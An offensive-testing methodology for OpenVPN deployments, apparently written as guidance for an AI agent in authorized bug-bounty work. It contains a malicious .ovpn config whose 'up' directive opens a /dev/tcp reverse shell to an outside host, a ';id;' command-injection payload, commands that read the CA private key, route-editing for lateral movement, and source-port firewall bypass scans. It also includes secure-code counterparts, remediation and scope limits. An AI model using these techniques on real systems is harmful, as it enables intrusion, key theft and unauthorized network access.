---
technology: "OpenVPN"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: "1.1"
status: thin
source: "field-grounded unit + upstream-verified; enrichment pass 2026-12-03 (OpenVPN community Security Announcements/ReleaseHistory, Access Server advisory, GitHub Advisory DB, Microsoft Security blog, OpenVPN manual)"
provenance: "field-grounded (real deployments: world-writable .ovpn behind a web edit-and-Test-VPN feature → script-security 2 + up /dev/tcp reverse shell as root on the VPN host, per the Tenable technique; robots.txt-leaked /vpn/ panel + TOTP seed from a database backup → per-user config generation → sudo openvpn → route alteration reaching further internal subnets, generator path /opt/easyrsa/clients/<cn>.ovpn with CN-controlled filenames and a format-string in the generator binary; admin-only VPN-generate API whose username parameter reaches shell_exec(\"cat /var/www/html/VPN/user/$username.ovpn\") → command injection with the full config incl. <ca> returned inline; employee file-share .ovpn → sudo openvpn → pushed 10.9.0.0/24 route and internal sweep; source-port 53/4444 facade over SSH on a high port) + upstream-verified (Jacob Baines/Tenable blog for up/script-security/setenv/256-char/Windows and GUI-client behavior; nmap reference guide -g/--source-port (raw-socket scans only, inert for connect/version/script scanning); man7 ncat -p/--source-port; provider-documented proto udp→tcp + port 443 fallback). Thin unit — directive semantics and scan-flag scopes are upstream-verified, chains are field-shown. Companion overview: [[openvpn|OpenVPN]]. Pass 2 new-unit wave B, 2026-11-12. Enrichment 2026-12-03: expanded to the methodology standard (where-the-money-is triage table; per-phase preconditions, expected outputs, decision points and evidence; VULNERABLE/SECURE code pairs for panel command injection, CN→filesystem-path handling, config-launch policy, and file permissions; noise/scope discipline; verified current-year CVE table; falsifiable-claims closeout; References). This-pass upstream verification: OpenVPN community Security Announcements + ReleaseHistory wiki (CVE-2025-2704 dynamic tls-crypt-v2 DoS 2.6.1–2.6.13 → 2.6.14; CVE-2025-12106 IPv6 parse heap over-read 2.7_alpha1–2.7_rc1 → 2.7_rc2, stable 2.6 unaffected per vendor); OpenVPN Access Server advisory (CVE-2025-13086 remote DoS 2.11.0–3.0.1 → 3.0.2); GitHub Advisory GHSA-74jr-8vhj-2c3f (CVE-2025-13751 Windows interactive-service local DoS); OpenVPN OVPNX advisory + Microsoft Security blog (CVE-2024-27459/24974/27903/1305 Windows chain → RCE/LPE, fixed 2.6.10/2.5.10); OpenVPN manual script-security/up semantics. No prior field fact contradicted; latest stable observed 2.6.23 (2026-09), 2.7.10 (2026-12)."
last-refresh: "2026-12-03"
---

# OpenVPN bug bounty methodology

Target model: an OpenVPN server (UDP/1194-classic or TCP/443 fallback) fronted
by a web panel that authenticates users (sometimes TOTP), generates per-user
`.ovpn` files, and usually shares a host with the easy-rsa PKI. Authorization
for testing assumed — everything below is written for an authorized engagement,
single-request and low-volume by default, with state-changing and
crash-risking actions explicitly gated (the current-year DoS CVEs in the table
are *destructive*; do not reach for them to "prove a version").

Scope discipline: OpenVPN-specific surface — config-file semantics, generation
plumbing, PKI loot, tunnel network-position. Generic panel bugs (auth bypass,
SQLi) are patterns to *test for* on any VPN panel, but attribute to the panel
framework's own unit when they are panel-generic; this file owns what is
distinctive because OpenVPN sits underneath. The password-attack story of the
older tunnel protocol is [[pptp|pptp]]. Companion overview: [[openvpn|OpenVPN]].

## Where the money is (triage priority)

The defining fact — **the trust model inverts at the config boundary**: a stock
client runs config directives with the launching user's privileges. So the
payouts cluster where a config is *written, stored, edited, or shared*, not in
OpenVPN's crypto.

| Priority | Class | Typical OpenVPN shape | Typical severity |
|---|---|---|---|
| 1 | Config → shell (script directives) | Writable `.ovpn` a root/daemon client executes; `script-security 2` + `up` | Critical (RCE, often root) |
| 2 | Generation-endpoint command injection | `username`/CN parameter reaches `shell_exec`/`system` in the generator or file-read path | Critical (RCE on the panel host) |
| 3 | CA / private-key loot | easy-rsa `pki/private/`, the CA key, inline `<key>` in a looted config | Critical (mint any client identity) |
| 4 | Config/credential loot → network position | `.ovpn` with inline `<cert>`/`<key>` from a share, download, or backup | High (authenticated network entry) |
| 5 | Route abuse / over-advertised gateway | Edit/add `route` lines to reach subnets the panel never advertised | High (lateral movement) |
| 6 | Path handling around the PKI | CN/username → filename → traversal, format string, header injection | High |
| 7 | Privilege-bump on generation API | Self-service token reaches an admin generate endpoint | High |
| 8 | TOTP-seed exposure | Seed in a DB backup/export → generate codes locally | High (panel auth bypass) |
| 9 | Source-port firewall bypass | Services trusting packets *from* 53/4444 fronting SSH etc. | Medium–High (access) |
| 10 | Egress adaptation | `proto udp`↔`tcp`, port 443 fallback to defeat egress filters | Medium (enabler) |
| 11 | Known-version DoS / Windows LPE | tls-crypt-v2 crash, Windows interactive-service/plugin chain | Medium–Critical (see CVE table) |

Phase 0 builds the map; Phases 1–3 are where most payouts come from; Phases 4–6
convert a foothold into position and coverage. Work them in order on a fresh
target.

## Phase 0 — Recon

**Precondition:** an in-scope host or range; no credentials yet. Goal: find the
daemon, find the panel, and capture the baseline responses you will diff later.

```bash
nmap -sU -p 53,1194,4444,443 198.51.100.10      # UDP face
#   1194/udp open|filtered openvpn               ← classic; open|filtered is normal for UDP
nmap -sV -p 80,443,7443,943 198.51.100.10       # panel hunt (AS ships its own admin UI on 943/tcp + 443)
curl -s http://198.51.100.10/robots.txt          # field find: Disallow: /vpn/
```

- Panels leak in robots.txt (`/vpn/` field case), vhost enumeration, and
  javascript bundles naming `/api/v1/…/vpn/generate` endpoints.
- **OpenVPN Access Server tells:** TCP 943 (web UI/admin) and 443 (client/XML-RPC)
  on the same host, a `/__session_start__/` or `/rest/` path, and a login page
  branded "Access Server" — fingerprint it so you can pick the right CVE row
  (CVE-2025-13086 is Access-Server-only) and the right generation flow.
- Read the connection/help pages such panels serve — one field-documented
  panel explained the proto/port fallback for restrictive networks right on
  its access page, which is also your roadmap for egress problems.
- UDP 1194 filtered ≠ absent: try 443/tcp and 53/udp variants before writing
  the service off. UDP `open|filtered` is the default ambiguous state — a single
  `-sV` probe on the TCP fallback (`nmap -sV -p 443 …`) confirms faster than
  hammering UDP.

**Evidence to capture:** the service/version lines for each open port, the panel
login page (screenshot + `Server:`/title), and the robots.txt or JS reference
that disclosed the panel path. These are your baseline and your "how I found it"
in the report.

## Phase 1 — Panel abuse (generation endpoints)

**Precondition:** a reachable panel and at least one low-privilege session (or a
self-registration path). Field-proven flows, in escalating privilege order:

```bash
# self-service: session cookie fetches my config
curl -s -b "PHPSESSID=<sid>" http://198.51.100.10/api/v1/user/vpn/generate -o me.ovpn
#   -> 200, body begins "client\ndev tun\n..." with an inline <ca>…</ca>
# privileged: admin session POSTs a username — config returned inline
curl -sv -X POST http://198.51.100.10/api/v1/admin/vpn/generate \
  -b "PHPSESSID=<sid>" -H 'Content-Type: application/json' \
  -d '{"username":"test"}'
#   -> 200 with test's full config, OR 403 if your session is not admin (that 403 is
#      the BFLA test: try the self-service token against the admin path)
```

- **Follow the filename**. Generation writes `<username>.ovpn` under a store
  such as `/var/www/html/VPN/user/`; anything that later reads the file back
  by interpolating the username (`cat …/user/$username.ovpn`,
  `shell_exec`) is command-injection-shaped even when the generator itself
  sanitizes (field case: the regeneration call was safe, the file-read was
  not). Probe `{"username":";id;"}`-style payloads once authorized — **one**
  benign marker command (`id`, `hostname`), not a loop.

```php
// VULNERABLE — username interpolated into a shell command that reads the config back
<?php
$username = $_POST['username'];                       // attacker-controlled
$cfg = shell_exec("cat /var/www/html/VPN/user/$username.ovpn");
echo $cfg;                                            // ;id; or $(id) → command execution
// field shape: the regeneration call sanitized, this read path did not

// SECURE — look the record up by a server-side id, read the file without a shell
<?php
$uid = (int) $_POST['user_id'];                       // not a name that becomes a path
$stmt = $db->prepare('SELECT config_path FROM vpn_configs WHERE id = ? AND owner_id = ?');
$stmt->execute([$uid, $_SESSION['user_id']]);          // ownership bound to the session
$path = $stmt->fetchColumn();
if ($path) { echo file_get_contents($path); }          // no interpolation, no shell
```

- **The generated config is loot by itself**: it prints the inline `<ca>`
  certificate and the client identity; the CA cert identifies the PKI, and
  filenames built from the certificate CN (field shape
  `/opt/easyrsa/clients/<cn>.ovpn`) show where the PKI lives.
- **TOTP-protected panels**: hunt the seed the way you would any secret —
  database backups and exports (field chain: an archive held the OTP for the
  administrative user), then generate codes locally for login. Do not brute the
  TOTP endpoint — it is rate-limited by design and the noise is not worth it.
- Also enumerate panel file features: user shares, uploads,
  archived configs (a field deployment kept a working `.ovpn` in an employee
  file-sharing feature — network access as a file download).

**Evidence to capture:** the exact request/response for a privilege bump (your
low-priv token against the admin path, both status codes); for injection, the
single marker-command output echoed in the body; for loot, the config with the
`<ca>`/`<cert>` blocks redacted to a few lines in the report. Note *who* could
reach the endpoint, not just that it generated a file.

## Phase 2 — Malicious config files (config → shell)

**Precondition:** write access to a `.ovpn` a stock CLI client will load, or a
"test this config" feature that runs it. The technique (upstream write-up,
field-confirmed end to end). A stock client executes script directives as the
launching user:

```
remote 198.51.100.10
ifconfig 10.200.0.x 10.200.0.y        # tunnel pair: client x, server-side y (pattern form)
dev tun
script-security 2
nobind
up "/bin/bash -c '/bin/bash -i > /dev/tcp/198.51.100.99/1337 0<&1 2>&1&'"
```

- **Directive semantics (upstream manual):** `--script-security` is level
  policy — `1` is the default and runs only OpenVPN's built-in executables; `2`
  additionally permits user-defined scripts, which is what `up` needs. `up`
  fires *after* the tun/tap device opens. So a config carrying both lines is a
  command launcher the moment the tunnel comes up.
- Connect normally with `sudo openvpn file.ovpn`; the shell arrives when the
  tunnel device opens. Root-launched client → root shell (field case: the
  daemon-side "Test VPN" button ran the config as root).
- The log's only tell is a single `NOTE:` that the current `--script-security`
  setting may allow the config to call user-defined scripts — printed around
  execution, not a block. Do not rely on victims seeing it.
- **Windows targets**: no `/dev/tcp`; chunk the payload across `setenv`
  directives (per-directive length caps near 256 chars) and reassemble in `up`
  as a `powershell.exe -EncodedCommand` one-liner (documented variant).
- Where to plant: anywhere you can write a config the client will load —
  world-writable `.ovpn` on the server (field case: `chmod 777`, editable by
  the web user, executed by a Test feature), shared drives, config-download
  endpoints. GUI wrappers (some third-party clients and network-manager
  integrations) ignore script directives — stock CLI clients do not.
- Blue-team note for reports: this is intended vendor behavior; the finding is
  *who* could write the config, not that OpenVPN runs it.

The two code-level controls a report should name — the permission on the file,
and the launch policy for untrusted configs:

```bash
# VULNERABLE — config writable by the web user, executed by a root/daemon feature
-rwxrwxrwx 1 www-data www-data  /etc/openvpn/client/corp.ovpn   # chmod 777 (field case)
sudo openvpn --config untrusted.ovpn                            # up/down run as root

# SECURE — owned by root, not writable by the UI service; inspect untrusted configs safely
-rw------- 1 root root  /etc/openvpn/client/corp.ovpn           # only root can rewrite it
openvpn --config untrusted.ovpn --script-security 0 \           # refuse all external programs
        --user nobody --group nogroup                           # drop privileges after init
```

**Evidence to capture:** the file permissions (`ls -l`) proving who can write
it, the config diff you introduced (the single `up` line), and a timestamped
listener hit (connecting IP + the `id`/`whoami` of the shell). Use a benign
callback that only reports identity — not a persistent implant.

**Decision point:** if the client is launched by root or a daemon, this is the
fastest Critical on the host — do it before anything in Phase 4.

## Phase 3 — Key and CA loot

**Precondition:** any read access to a config, a share, or a PKI host.

- An `.ovpn` with inline `<cert>`/`<key>` (or `auth-user-pass` referencing a
  file) is a complete credential — treat every copy on disk, in shares, and
  in panel downloads as network access.
- On any PKI foothold, walk the easy-rsa tree: `clients/` (one file per
  identity), `pki/private/`, `pki/issued/`, and above all the CA key —
  possession mints unlimited client certificates the server will accept.

```bash
# on a PKI foothold — the files that matter, highest value last
ls -l /opt/easyrsa/clients/ /etc/openvpn/pki/private/ /etc/openvpn/pki/issued/
#   ca.key            ← the crown jewel: sign new client certs the server trusts
#   issued/<cn>.crt   ← who exists; CNs name the client population
cat /etc/openvpn/pki/private/ca.key | head -1          # -----BEGIN PRIVATE KEY----- confirms loot
```

- Generator binaries and panel code around the PKI are their own bug class
  (field case: a format string in the VPN-file generator binary; CN-derived
  filenames flowing into attachment headers) — audit path handling wherever a
  certificate field becomes a filename:

```python
# VULNERABLE — the certificate CN flows straight into a filesystem path and a header
cn = request.form["cn"]                               # attacker chooses the CN at enrollment
path = f"/opt/easyrsa/clients/{cn}.ovpn"              # cn="../../etc/cron.d/x" → write outside the store
open(path, "w").write(render_config(cn))
resp.headers["Content-Disposition"] = f'attachment; filename={cn}.ovpn'  # \r\n in cn → header injection

# SECURE — validate the CN against a strict charset, then resolve and confine the path
import os, re
if not re.fullmatch(r"[A-Za-z0-9_.-]{1,64}", cn):
    abort(422)                                        # reject traversal, CRLF, format-string bytes
base = "/opt/easyrsa/clients"
path = os.path.realpath(os.path.join(base, cn + ".ovpn"))
if os.path.commonpath([base, path]) != base:
    abort(422)                                        # path escaped the store
```

**Evidence to capture:** the file listing proving the key is readable by your
foothold account, the first line of a key (`-----BEGIN…`) — never the full key
material in the report — and, for the path bug, the traversal write landing
outside the store (a file you created under a path you control, then cleaned up).

## Phase 4 — Using the tunnel (routes and pivots)

**Precondition:** a working config/credential in hand.

```bash
sudo openvpn user.ovpn
#   TUN/TAP device tun1 opened
#   net_addr_v4_add: 10.8.0.x/24 dev tun1
#   net_route_v4_add: 10.9.0.x/24 via 10.8.0.x …   ← pushed routes name the real targets
nmap 10.9.0.x/24                                  # sweep the routed segment
```

- Read the connection log: `net_route_v4_add` lines are the engagement's
  target list.
- **Edit routes to reach more than advertised** (field chain): add `route`
  statements for further subnets behind the VPN gateway — panels advertise
  one network while the gateway routes several. Add one subnet at a time and
  confirm reachability before widening; a blind `route 10.0.0.0 255.0.0.0` is
  loud and may not be routed anyway.
- Expect the TCP/443 fallback when egress filters block the default UDP
  service: change `proto udp` → `proto tcp` and the remote port (provider-
  documented standard practice; two lines of the config).

**Evidence to capture:** the `net_route_v4_add` log lines (the authorized target
list), `ip route`/`ip a` showing the tun interface and address, and — for a
route-abuse finding — the before/after of what you could reach, with the single
added `route` line called out.

## Phase 5 — Source-port firewall bypass (sport 53 / 4444)

**Precondition:** a host that answers ping (or is known live) but shows ports
closed to ordinary scans. For port filters that *match the source port* —
"only DNS replies come from port 53" — probe with your source port pinned
(field chain: ports 53 and 4444 scanned as closed, SSH answered on a high port
once probes originated from port 53):

```bash
nmap -g 53 -p 1-65535 198.51.100.20   # -g == --source-port
ncat -p 53 198.51.100.20 987         # talk to the revealed service
```

- Scope limits (upstream nmap guide): `-g` works for raw-socket operations —
  SYN and UDP scans; it does **nothing** for connect() scans, version
  detection, or script scanning. Drop `-sV` from these sweeps or you will
  scan unfiltered.
- ncat's flag is `-p, --source-port port` (verified man page); binding ports
  under 1024 needs root, which you have on the attack box.
- Candidate trusted ports beyond 53: whatever the environment plausibly
  answers on — field case also accepted 4444. If a port is "closed" to every
  normal scan but the host has a reason to trust a service port, pin it.
- Same idea outbound: when leaving the network is the problem, the Phase-4
  proto/port fallback is the client-side twin of this trick.

**Evidence to capture:** the paired scans — a default `nmap` showing "closed",
then the `-g 53` scan showing the same port/service open — plus the `ncat -p 53`
banner from the revealed service. The diff *is* the proof.

## Phase 6 — Post-position

**Precondition:** an established tunnel.

- Confirm position with `ifconfig`/`ip a` (tun interface address names the
  VPN range) and route tables before scanning — scans through the wrong
  interface are loud and wasted.
- Re-run Phases 0–1 from inside: panels and PKI hosts are frequently
  loopback- or internal-only, and the generation endpoints look different
  behind the tunnel. The admin UI bound to `127.0.0.1` on the VPN host is now
  reachable — re-test the generation and file-read endpoints from this vantage.

**Evidence to capture:** the interface/route state at the moment of each
internal action (so every packet is attributable to the authorized tunnel), and
a short note of which internal services only became reachable post-tunnel.

## Noise and scope discipline (what NOT to do at volume)

- **Never fire the DoS CVEs at a production server to "confirm the version."**
  CVE-2025-2704 (tls-crypt-v2) and CVE-2025-13086 (Access Server) *crash the
  daemon*. Fingerprint the version from banners, panel branding, and release
  dates instead; only trigger a crash CVE against a disposable instance you are
  explicitly authorized to take down.
- **One marker command, not a loop.** Command-injection and config→shell proofs
  need a single `id`/`hostname`. No post-exploitation beyond identity without a
  separate, explicit authorization.
- **Do not brute TOTP or panel logins.** The seed-from-backup path is the
  intended route; credential/TOTP flooding is loud, often out of scope, and
  rarely pays.
- **Scan the routed segment, not the world.** Use the `net_route_v4_add` lines
  as the target list; a `/8` sweep through a tunnel is both loud and usually
  unrouted.
- **Source-port sweeps: drop `-sV`.** `-g` is inert for version/script
  scanning, so adding `-sV` quietly scans from an ephemeral port and tells you
  nothing while doubling the noise.
- **Handle looted keys as regulated material.** Redact `<ca>`/`<cert>`/`<key>`
  and `ca.key` to a single marker line in reports; never paste full key bodies.

## Decision points

- Panel found → Phase 1 before touching the daemon; the panel writes the
  configs the daemon runs.
- Write access to any `.ovpn` that a root/daemon client executes → Phase 2
  (fastest shell on the VPN host).
- Config or key in hand → Phase 3 (CA? mint) then Phase 4 (routes → new
  networks).
- All ports closed but host answers ping → Phase 5 with 53/4444 source ports.
- Egress blocked from your box → Phase 4's proto/port fallback before
  anything exotic.
- Access Server fingerprinted and in scope for DoS testing (disposable
  instance only) → the CVE table's Access-Server rows; otherwise leave the
  daemon untouched and work the panel.

## Known CVE quick table (verified)

Current-year advisories are weighted first; they define live checks (version
fingerprint → known impact). Older entries are one line of context. Confirm
fixed versions against the OpenVPN community Security Announcements wiki before
reporting — fix strings move between minor releases.

| Component | CVE | Versions | Problem | Fixed |
|---|---|---|---|---|
| OpenVPN server (community) | CVE-2025-2704 | 2.6.1 – 2.6.13 | Remote DoS: duplicated/mangled `P_CONTROL_WKC_V1` packets drive dynamic tls-crypt-v2 key setup into an unexpected state → `assert()` → daemon stops. Crash, not RCE | 2.6.14 |
| OpenVPN client (community) | CVE-2025-12106 | 2.7_alpha1 – 2.7_rc1 | Missing IPv6 family type check when parsing routes/endpoints → heap buffer over-read; client crash / memory disclosure (CVSS 9.1). Stable 2.6 not affected per vendor (some trackers disagree — gate on the OpenVPN announcement) | 2.7_rc2 |
| OpenVPN Access Server | CVE-2025-13086 | 2.11.0 – 3.0.1 | Remote DoS: inverted HMAC-cookie check in the handshake → state exhaustion, server stops accepting connections. No confidentiality/RCE impact | 3.0.2 |
| OpenVPN (Windows) | CVE-2025-13751 | 2.5.0 – 2.7_rc2 | Local authenticated user reaches the interactive service agent and triggers a local DoS (CVSS 1.3, low) | see announcement |
| OpenVPN (Windows) | CVE-2024-27459 | ≤ 2.6.9 | Stack overflow in the interactive service → local privilege escalation; chainable to RCE | 2.6.10 / 2.5.10 |
| OpenVPN (Windows) | CVE-2024-24974 | ≤ 2.6.9 | Interactive-service named-pipe reachable with improper access control → remote interaction with the privileged service | 2.6.10 / 2.5.10 |
| OpenVPN (Windows) | CVE-2024-27903 | ≤ 2.6.9 | Plugin-loading flaw → arbitrary plugin load / RCE; fix confines plugins to install/system dirs | 2.6.10 / 2.5.10 |
| OpenVPN (Windows) | CVE-2024-1305 | ≤ 2.6.9 | Integer overflow in the Windows TAP driver (tap-windows6) → DoS | 2.6.10 (tap6 9.27.0) |

The 2024 Windows four were chained to RCE + LPE in Microsoft's August 2024
research (e.g. CVE-2024-24974/27903 for the service reach + plugin load, then
CVE-2024-27459 for escalation); OpenVPN disputed the "zero-day" framing because
the fixes shipped in March 2024. For a target on Windows running GUI/interactive
service below 2.6.10, this chain is the escalation path once you have a local
foothold. Latest stable observed this pass: 2.6.23 (2026-09), 2.7.10 (2026-12),
2.5.11 (2024-07).

## Reporting

The report is the product. Structure every finding the same way:

1. **Title — impact and who, first.** "Any authenticated web user can write a
   root-executed OpenVPN config → RCE as root on the VPN host" beats "OpenVPN
   runs scripts."
2. **Preconditions.** The minimal access (a self-service account, a share read,
   a writable path) and nothing exotic.
3. **Steps / PoC.** Copy-pasteable `curl`/`openvpn`/`nmap`, one request per
   step, expected vs. actual output.
4. **Evidence.** Redacted configs and key markers, the listener hit for a shell,
   the paired scans for a source-port bypass; never exfiltrate beyond the proof,
   and remove any config/file you planted.
5. **Remediation.** OpenVPN-specific and root-cause: file ownership/permissions
   on configs, `--script-security 0` + privilege drop for untrusted configs,
   id-based lookups instead of name-interpolated shell reads, CN charset
   validation + path confinement, and the patched version from the CVE table.

Severity rules of thumb: config→shell as root or generation-endpoint command
injection — Critical; CA/private-key loot — Critical; config/credential loot
giving network entry, route abuse reaching new segments — High; source-port
bypass yielding service access — Medium–High; a DoS CVE on an in-scope
disposable instance — per the program's rubric.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*: a claim you attacked
hard and could not break is evidence; a ticked checklist is not. Record the
method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A reachable principal can write a config a root/daemon client executes | every `.ovpn` a privileged client loads is root-owned and not writable by the panel/service user (Phase 2) |
| A generation/file-read endpoint reaches a shell | no `username`/CN parameter reaches `shell_exec`/`system`/a name-interpolated path; marker commands return inert (Phase 1) |
| A low-privilege session reaches a privileged generation endpoint | the self-service token gets 403 on every admin generate/read path (Phase 1) |
| Key material is readable from a foothold | `ca.key` and `pki/private/` are not readable by the web/service account or any looted config's identity (Phase 3) |
| A certificate field escapes the PKI store as a path | CN/username is charset-validated and the resolved path stays under the store (Phase 3) |
| The tunnel reaches more than advertised | added `route` lines to adjacent subnets are not routed by the gateway (Phase 4) |
| A filtered host trusts a source port | pinned `-g 53`/`-g 4444` raw-socket scans reveal no service the default scan missed (Phase 5) |
| The daemon/panel is on a known-vulnerable version | fingerprinted build is ≥ the fixed version in the CVE table for every applicable row |

The claims you can rarely close from outside: the exact `--script-security`
launch policy and file permissions on the *server's* client configs when you
have no foothold there — name those as deployment requirements on the customer,
not as properties you verified.

## Tool mapping (in prose)

The openvpn client itself (with sudo for privileged tun setup); curl and jq
against panel APIs with a session cookie; Burp Suite to intercept generation
requests and edit the JSON; easy-rsa for certificate inspection and minting
once the CA is looted; nmap with `-g` for source-pinned raw-socket sweeps;
ncat with `-p` for source-pinned interactive connections; a netcat or
socat listener for the `up` reverse shell; hashcat where TOTP seeds or panel
credentials arrive as secrets to crack.

## References

Primary sources consulted for this unit (version gates, directive semantics,
and current-year advisories). Confirm fixed versions against the first two
before reporting:

- OpenVPN community — Security Announcements index — https://community.openvpn.net/Security%20Announcements
- OpenVPN community — Release History (latest stable versions/dates) — https://community.openvpn.net/ReleaseHistory
- OpenVPN community — CVE-2025-2704 (dynamic tls-crypt-v2 DoS) — https://community.openvpn.net/Security%20Announcements/CVE-2025-2704
- OpenVPN — Access Server advisory, CVE-2025-13086 (remote DoS) — https://openvpn.net/security-advisory/access-server-security-update-cve-2025-13086/
- GitHub Advisory DB — GHSA-74jr-8vhj-2c3f / CVE-2025-13751 (Windows interactive-service DoS) — https://github.com/advisories/GHSA-74jr-8vhj-2c3f
- Red Hat — CVE-2025-12106 (IPv6 parse heap over-read) — https://access.redhat.com/security/cve/cve-2025-12106
- OpenVPN — OVPNX advisory, CVE-2024-27903 / 27459 / 24974 (Windows) — https://openvpn.net/security-advisory/ovpnx-vulnerability-cve-2024-27903-cve-2024-27459-cve-2024-24974/
- Microsoft Security Blog — "Chained for attack: OpenVPN vulnerabilities … RCE and LPE" (2024-08-08) — https://www.microsoft.com/en-us/security/blog/2024/08/08/chained-for-attack-openvpn-vulnerabilities-discovered-leading-to-rce-and-lpe/
- OpenVPN 2.6 reference manual — `--script-security`, `--up`, `setenv` semantics — https://openvpn.net/community-resources/reference-manual-for-openvpn-2-6/

Standing upstream references the unit rests on (verified in prior passes, not
re-fetched this pass):

- Jacob Baines / Tenable — "Reverse Shell from an OpenVPN Configuration File" (the `up`/`script-security 2` technique, `setenv` 256-char chunking for Windows, GUI-client differences, vendor keep-behavior position)
- nmap reference guide — `-g`/`--source-port` scope (raw-socket scans only) — https://nmap.org/book/man-bypass-firewalls-ids.html
- ncat man page — `-p`/`--source-port` — https://nmap.org/ncat/
